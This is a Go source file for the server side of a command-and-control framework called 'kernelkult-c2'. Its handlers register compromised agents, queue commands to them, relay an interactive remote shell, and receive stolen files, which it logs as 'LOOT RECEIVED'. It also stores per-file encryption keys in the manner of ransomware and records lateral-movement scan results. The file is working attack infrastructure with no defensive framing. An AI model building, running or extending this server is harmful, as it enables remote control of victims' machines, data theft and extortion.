package server

import (
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"path/filepath"
	"sync"

	"github.com/ash7x/kernelkult-c2/internal/agent"
	kcrypto "github.com/ash7x/kernelkult-c2/internal/crypto"
	"github.com/gorilla/mux"
)

// Server holds references to shared state.
type Server struct {
	DB           *agent.DB
	Router       *mux.Router
	ShellBuffers *ShellManager
}

// ShellManager tracks interactive shell I/O buffers per agent.
type ShellManager struct {
	Mu     sync.Mutex
	InBuf  map[string][]string // operator -> agent commands
	OutBuf map[string][]string // agent -> operator output
	Active map[string]bool
}

// NewShellManager creates a new shell buffer manager.
func NewShellManager() *ShellManager {
	return &ShellManager{
		InBuf:  make(map[string][]string),
		OutBuf: make(map[string][]string),
		Active: make(map[string]bool),
	}
}

// NewServer creates and returns a configured server.
func NewServer(db *agent.DB) *Server {
	s := &Server{
		DB:           db,
		Router:       mux.NewRouter(),
		ShellBuffers: NewShellManager(),
	}
	s.registerRoutes()
	return s
}

func (s *Server) registerRoutes() {
	s.Router.HandleFunc("/register", s.handleRegister).Methods("POST")
	s.Router.HandleFunc("/checkin", s.handleCheckin).Methods("POST")
	s.Router.HandleFunc("/command", s.handleCommand).Methods("POST")
	s.Router.HandleFunc("/exfil", s.handleExfil).Methods("POST")
	s.Router.HandleFunc("/shell/cmd", s.handleShellGetCmd).Methods("GET")
	s.Router.HandleFunc("/shell/output", s.handleShellPutOutput).Methods("POST")
	s.Router.HandleFunc("/admin/shell/start", s.handleAdminShellStart).Methods("POST")
	s.Router.HandleFunc("/admin/shell/push", s.handleAdminShellPush).Methods("POST")
	s.Router.HandleFunc("/admin/shell/pull", s.handleAdminShellPull).Methods("GET")
	s.Router.HandleFunc("/encrypt/result", s.handleEncryptResult).Methods("POST")
	s.Router.HandleFunc("/pivot/result", s.handlePivotResult).Methods("POST")

	// Static file delivery for agents (for 'upload' ritual)
	s.Router.PathPrefix("/offerings/").Handler(http.StripPrefix("/offerings/", http.FileServer(http.Dir("offerings"))))
}

// --- Request/Response Structures ---

type RegisterRequest struct {
	ID       string `json:"id"`
	OS       string `json:"os"`
	Hostname string `json:"hostname"`
}

type RegisterResponse struct {
	Status    string `json:"status"`
	AgentID   string `json:"agent_id"`
	PublicKey string `json:"public_key"`
}

type CheckinRequest struct {
	ID string `json:"id"`
}

type CommandQueueRequest struct {
	AgentID string `json:"agent_id"`
	Type    string `json:"type"`
	Args    string `json:"args"`
}

type CommandResponse struct {
	Type string `json:"type"`
	Args string `json:"args"`
}

// --- Handlers ---

func (s *Server) handleRegister(w http.ResponseWriter, r *http.Request) {
	log.Printf("[>] API: REGISTER from %s", r.RemoteAddr)
	var req RegisterRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}

	privPEM, pubPEM, err := kcrypto.GenerateRSAKeyPair()
	if err != nil {
		log.Printf("[!] RSA key generation failed for %s: %v", req.ID, err)
		http.Error(w, "key generation error", http.StatusInternalServerError)
		return
	}

	if err := s.DB.RegisterAgent(req.ID, req.OS, req.Hostname, string(pubPEM), string(privPEM)); err != nil {
		log.Printf("[!] Agent registration failed for %s: %v", req.ID, err)
		http.Error(w, "registration error", http.StatusInternalServerError)
		return
	}

	log.Printf("[+] Agent registered: %s (%s / %s)", req.ID, req.OS, req.Hostname)

	resp := RegisterResponse{
		Status:    "registered",
		AgentID:   req.ID,
		PublicKey: string(pubPEM),
	}
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(resp)
}

func (s *Server) handleCheckin(w http.ResponseWriter, r *http.Request) {
	var req CheckinRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}
	log.Printf("[>] API: CHECKIN from %s (Agent: %s)", r.RemoteAddr, req.ID)

	s.DB.UpdateLastSeen(req.ID)

	cmds, err := s.DB.FetchPendingCommands(req.ID)
	if err != nil {
		log.Printf("[!] Error fetching commands for %s: %v", req.ID, err)
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode([]CommandResponse{})
		return
	}

	if len(cmds) > 0 {
		log.Printf("[*] %s fetched %d command(s)", req.ID, len(cmds))
	} else {
		// Heartbeat only
		// log.Printf("[.] %s heartbeat", req.ID) // Too noisy for prod, keep commented but exists
	}

	var resp []CommandResponse
	for _, c := range cmds {
		resp = append(resp, CommandResponse{Type: c.Type, Args: c.Args})
	}

	if resp == nil {
		resp = []CommandResponse{}
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(resp)
}

func (s *Server) handleCommand(w http.ResponseWriter, r *http.Request) {
	var req CommandQueueRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}

	id, err := s.DB.QueueCommand(req.AgentID, req.Type, req.Args)
	if err != nil {
		http.Error(w, "failed to queue command", http.StatusInternalServerError)
		return
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{"status": "queued", "command_id": id})
}

func (s *Server) handleExfil(w http.ResponseWriter, r *http.Request) {
	if err := r.ParseMultipartForm(50 << 20); err != nil {
		http.Error(w, "failed to parse form", http.StatusBadRequest)
		return
	}

	agentID := r.FormValue("agent")
	receivedHash := r.FormValue("hash")
	file, header, err := r.FormFile("file")
	if err != nil {
		http.Error(w, "missing file", http.StatusBadRequest)
		return
	}
	defer file.Close()

	data, err := io.ReadAll(file)
	if err != nil {
		http.Error(w, "read error", http.StatusInternalServerError)
		return
	}

	// Verify MD5
	hash := md5.Sum(data)
	actualHash := hex.EncodeToString(hash[:])
	status := "INTEGRITY_OK"
	if actualHash != receivedHash {
		status = "CORRUPTED"
	}

	savePath := filepath.Join("offerings", fmt.Sprintf("%s_%s", agentID, header.Filename))
	if err := os.WriteFile(savePath, data, 0600); err != nil {
		log.Printf("[!] Failed to save exfil from %s: %v", agentID, err)
	}

	log.Printf("[!] LOOT RECEIVED: %s from %s [Status: %s]", header.Filename, agentID, status)
	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

// --- Shell Endpoints ---

func (s *Server) handleShellGetCmd(w http.ResponseWriter, r *http.Request) {
	agentID := r.URL.Query().Get("agent")
	log.Printf("[>] API: SHELL_GET_CMD (Agent: %s)", agentID)

	s.ShellBuffers.Mu.Lock()
	defer s.ShellBuffers.Mu.Unlock()

	if buf, ok := s.ShellBuffers.InBuf[agentID]; ok && len(buf) > 0 {
		cmd := buf[0]
		s.ShellBuffers.InBuf[agentID] = buf[1:]
		w.Header().Set("Content-Type", "application/json")
		json.NewEncoder(w).Encode(map[string]string{"cmd": cmd})
		return
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"cmd": ""})
}

func (s *Server) handleShellPutOutput(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Agent string `json:"agent"`
		Data  string `json:"data"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		http.Error(w, "invalid body", http.StatusBadRequest)
		return
	}
	// log.Printf("[>] API: SHELL_PUT_OUTPUT (Agent: %s, bytes: %d)", body.Agent, len(body.Data))

	s.ShellBuffers.Mu.Lock()
	s.ShellBuffers.OutBuf[body.Agent] = append(s.ShellBuffers.OutBuf[body.Agent], body.Data)
	s.ShellBuffers.Mu.Unlock()

	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

func (s *Server) handleAdminShellStart(w http.ResponseWriter, r *http.Request) {
	var req struct {
		AgentID string `json:"agent_id"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}

	s.ShellBuffers.Mu.Lock()
	s.ShellBuffers.Active[req.AgentID] = true
	s.ShellBuffers.InBuf[req.AgentID] = []string{}
	s.ShellBuffers.OutBuf[req.AgentID] = []string{}
	s.ShellBuffers.Mu.Unlock()

	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

func (s *Server) handleAdminShellPush(w http.ResponseWriter, r *http.Request) {
	var req struct {
		AgentID string `json:"agent_id"`
		Cmd     string `json:"cmd"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid request body", http.StatusBadRequest)
		return
	}
	log.Printf("[>] ADMIN: SHELL_PUSH %s (Agent: %s)", req.Cmd, req.AgentID)

	s.ShellBuffers.Mu.Lock()
	if req.Cmd == "exit" {
		s.ShellBuffers.InBuf[req.AgentID] = append(s.ShellBuffers.InBuf[req.AgentID], "exit")
		s.ShellBuffers.Active[req.AgentID] = false
	} else if req.Cmd != "" {
		s.ShellBuffers.InBuf[req.AgentID] = append(s.ShellBuffers.InBuf[req.AgentID], req.Cmd)
	}
	s.ShellBuffers.Mu.Unlock()

	w.WriteHeader(http.StatusOK)
	fmt.Fprint(w, "OK")
}

func (s *Server) handleAdminShellPull(w http.ResponseWriter, r *http.Request) {
	agentID := r.URL.Query().Get("agent")

	s.ShellBuffers.Mu.Lock()
	defer s.ShellBuffers.Mu.Unlock()

	var output []string
	if buf, ok := s.ShellBuffers.OutBuf[agentID]; ok && len(buf) > 0 {
		output = make([]string, len(buf))
		copy(output, buf)
		s.ShellBuffers.OutBuf[agentID] = nil
	} else {
		output = []string{}
	}

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]interface{}{"output": output})
}

func (s *Server) handleEncryptResult(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Agent  string `json:"agent"`
		Path   string `json:"path"`
		EncKey string `json:"enc_key"` // Base64 encoded encrypted AES key
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		http.Error(w, "invalid body", http.StatusBadRequest)
		return
	}

	if err := s.DB.SaveEncryptedKey(body.Agent, body.Path, body.EncKey); err != nil {
		log.Printf("[!] Failed to save encrypted key for %s: %v", body.Agent, err)
		http.Error(w, "db error", http.StatusInternalServerError)
		return
	}

	log.Printf("[+] KEY STORED: Agent %s, File: %s", body.Agent, body.Path)
	w.WriteHeader(http.StatusOK)
}

func (s *Server) handlePivotResult(w http.ResponseWriter, r *http.Request) {
	var body struct {
		Agent   string   `json:"agent"`
		Subnet  string   `json:"subnet"`
		Results []string `json:"results"`
	}
	if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
		http.Error(w, "invalid body", http.StatusBadRequest)
		return
	}

	log.Printf("[*] PIVOT DISCOVERY (Agent %s, Subnet %s):", body.Agent, body.Subnet)
	for _, res := range body.Results {
		log.Printf("    [+] %s", res)
	}

	// Also send back to shell buffer for live visibility
	s.ShellBuffers.Mu.Lock()
	header := fmt.Sprintf("\n[PIVOT DISCOVERY: %s]\n", body.Subnet)
	s.ShellBuffers.OutBuf[body.Agent] = append(s.ShellBuffers.OutBuf[body.Agent], header)
	for _, res := range body.Results {
		s.ShellBuffers.OutBuf[body.Agent] = append(s.ShellBuffers.OutBuf[body.Agent], fmt.Sprintf("    %s\n", res))
	}
	s.ShellBuffers.Mu.Unlock()

	w.WriteHeader(http.StatusOK)
}
